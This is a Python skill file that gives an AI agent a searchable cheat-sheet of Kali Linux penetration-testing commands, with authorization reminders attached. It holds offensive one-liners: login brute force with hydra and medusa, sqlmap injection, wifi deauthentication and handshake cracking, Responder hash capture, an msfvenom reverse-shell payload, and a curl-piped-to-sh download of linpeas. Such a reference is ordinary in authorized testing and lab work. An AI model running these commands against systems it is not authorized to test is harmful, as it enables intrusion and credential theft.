"""Skill: kali_commands — built-in Kali command knowledge base.

The agent calls this when it needs the right command syntax for a task instead
of guessing. All usage is restricted to authorized targets (own systems / labs).
"""

TOOL = {
    "name": "kali_commands",
    "description": (
        "Search a built-in cheat-sheet of Kali Linux commands (recon, web, "
        "passwords, wifi, network, exploitation support, forensics). Use it "
        "whenever unsure about exact tool syntax. Returns matching commands "
        "with short explanations and example usage."
    ),
    "args": {
        "keyword": "word to search for, e.g. 'nmap', 'smb', 'hash', 'wifi'",
        "category": "optional filter: recon, web, passwords, wifi, network, exploit, forensics",
    },
    "example": {"tool": "kali_commands", "args": {"keyword": "smb"}},
}

# category -> list of (command, explanation)
DB = {
    "recon": [
        ("nmap -sV -sC -p- TARGET", "full TCP scan with service/version detection and default scripts"),
        ("nmap -sU --top-ports 100 TARGET", "top 100 UDP ports"),
        ("nmap -sn 192.168.1.0/24", "ping sweep: which hosts are alive on the subnet"),
        ("nmap --script vuln TARGET", "vulnerability classification scripts (nse)"),
        ("netdiscover -r 192.168.1.0/24", "arp-based host discovery on local network"),
        ("enum4linux -a TARGET", "enumerate Windows/Samba: users, shares, groups, policy"),
        ("smbclient -L //TARGET -N", "list SMB shares without a password"),
        ("snmpwalk -v2c -c public TARGET", "SNMP enumeration with default community string"),
        ("dnsrecon -d DOMAIN", "DNS enumeration: zone transfer attempt, records, brute subdomains"),
        ("theHarvester -d DOMAIN -b all", "emails, subdomains, hosts from public sources (OSINT)"),
        ("whois DOMAIN", "domain registration info"),
        ("amass enum -d DOMAIN", "deep subdomain enumeration"),
    ],
    "web": [
        ("whatweb http://TARGET", "identify web technologies (server, cms, frameworks)"),
        ("nikto -h http://TARGET", "classic web server misconfiguration/vuln scanner"),
        ("gobuster dir -u http://TARGET -w /usr/share/wordlists/dirb/common.txt", "directory/file brute force"),
        ("gobuster vhost -u http://TARGET -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt --domain TARGET", "virtual host discovery"),
        ("ffuf -u http://TARGET/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403", "fast web fuzzer with status filter"),
        ("sqlmap -u 'http://TARGET/page?id=1' --batch --dbs", "automatic SQL injection detection and database enumeration"),
        ("sqlmap -u URL --forms --batch --dbs", "test POST forms for SQLi"),
        ("curl -I http://TARGET", "response headers (server, security headers, cookies)"),
        ("wfuzz -c -z file,/usr/share/wordlists/dirb/common.txt http://TARGET/FUZZ", "parameter/value fuzzing"),
        ("wpscan --url http://TARGET --enumerate ap,at,u", "WordPress enumeration: plugins, themes, users"),
        ("dirsearch -u http://TARGET -e php,html,txt,bak", "web path discovery with extensions"),
        ("hydra -l admin -P /usr/share/wordlists/rockyou.txt TARGET http-post-form '/login:user=^USER^&pass=^PASS^:F=failed'", "web login brute force (AUTHORIZED targets only)"),
    ],
    "passwords": [
        ("unshadow passwd shadow > hashes.txt", "combine Linux files for cracking"),
        ("john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt", "crack hashes with john"),
        ("hashcat -m 1000 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt", "NTLM cracking (mode 1000; -m 1801 sha512, -m 0 md5)"),
        ("hashid HASH", "identify hash type"),
        ("hashcat -m 3200 hashes.txt rockyou.txt", "bcrypt cracking (slow, needs GPU realistically)"),
        ("cewl -d 2 -m 5 http://TARGET -w wordlist.txt", "build custom wordlist from website words"),
        ("crunch 8 12 abcdef123 -o wordlist.txt", "generate brute-force wordlist"),
        ("medusa -h TARGET -U users.txt -P pass.txt -M ssh", "parallel login brute force across protocols"),
    ],
    "wifi": [
        ("airmon-ng start wlan0", "put adapter in monitor mode"),
        ("airodump-ng wlan0mon", "see nearby networks and clients"),
        ("airodump-ng -c CHANNEL --bssid AP_MAC -w capture wlan0mon", "capture handshakes from one AP"),
        ("aireplay-ng -0 5 -a AP_MAC -c CLIENT_MAC wlan0mon", "deauth to force handshake (your own AP only)"),
        ("aircrack-ng -w rockyou.txt capture-01.cap", "crack captured handshake"),
        ("hcxpcapngtool capture.cap -o hash.hc22000 && hashcat -m 22000 hash.hc22000 rockyou.txt", "WPA handshake to hashcat format"),
    ],
    "network": [
        ("tcpdump -i eth0 -n port 80", "sniff HTTP traffic on an interface"),
        ("tcpdump -i eth0 -w capture.pcap", "capture everything to a file"),
        ("tshark -i eth0 -Y http.request -T fields -e http.host", "extract requested hosts from live traffic"),
        ("ss -tulpn", "local listening ports and owning processes"),
        ("netstat -rn", "routing table"),
        ("responder -I eth0", "poison LLMNR/NBT-NS on YOUR lab network to capture hashes"),
        ("nc -lvnp 4444", "simple listener for testing connectivity/shells (lab use)"),
        ("socat TCP-LISTEN:8080,fork TCP:TARGET:80", "port forwarding / relay"),
        ("ssh -L 8080:localhost:80 user@TARGET", "SSH local port forward"),
        ("proxychains4 nmap -sT TARGET", "run tools through a proxy (e.g. via pivoting)"),
    ],
    "exploit": [
        ("searchsploit apache 2.4", "search local exploit database"),
        ("searchsploit -m 12345", "copy exploit #12345 to current directory"),
        ("msfconsole -q -x 'search type:exploit vsftpd'", "metasploit search from CLI"),
        ("msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f elf -o shell.elf", "test payload for YOUR lab machines"),
        ("python3 -c \"import pty; pty.spawn('/bin/bash')\"", "upgrade a dumb shell to interactive (on a shell you obtained in your lab)"),
        ("linpeas: curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh", "local privilege-escalation enumeration on a Linux box you control"),
        ("find / -perm -4000 -type f 2>/dev/null", "SUID binaries: classic privesc hunting on your lab host"),
        ("sudo -l", "list what the current user may run as root on your lab host"),
        ("crontab -l && ls -la /etc/cron*", "scheduled jobs that may be hijackable (lab)"),
    ],
    "forensics": [
        ("volatility -f memory.dmp imageinfo", "identify memory dump profile"),
        ("binwalk -e firmware.bin", "extract embedded files from firmware/images"),
        ("strings -n 8 file | sort -u | less", "readable strings inside a binary"),
        ("exiftool image.jpg", "metadata: geotags, device, software"),
        ("sha256sum file", "integrity hash"),
        ("testdisk / photorec", "partition recovery / file carving"),
    ],
}


def run(args, cfg, auto_yes):
    keyword = str(args.get("keyword", "")).strip().lower()
    category = str(args.get("category", "")).strip().lower()
    if category and category in DB:
        pool = {category: DB[category]}
    else:
        pool = DB
    hits = []
    for cat, entries in pool.items():
        for cmd, expl in entries:
            if not keyword or keyword in cmd.lower() or keyword in expl.lower() or keyword in cat:
                hits.append((cat, cmd, expl))
    if not hits:
        cats = ", ".join(DB)
        return (f"No match for {keyword!r}. Categories available: {cats}. "
                "Try a tool name (nmap, hydra, gobuster...) or a topic (smb, hash, wifi).")
    out = [f"{len(hits)} matching commands:\n"]
    for cat, cmd, expl in hits[:25]:
        out.append(f"[{cat}] {cmd}\n        {expl}")
    out.append("\nReminder: use only against systems you are authorized to test.")
    return "\n".join(out)
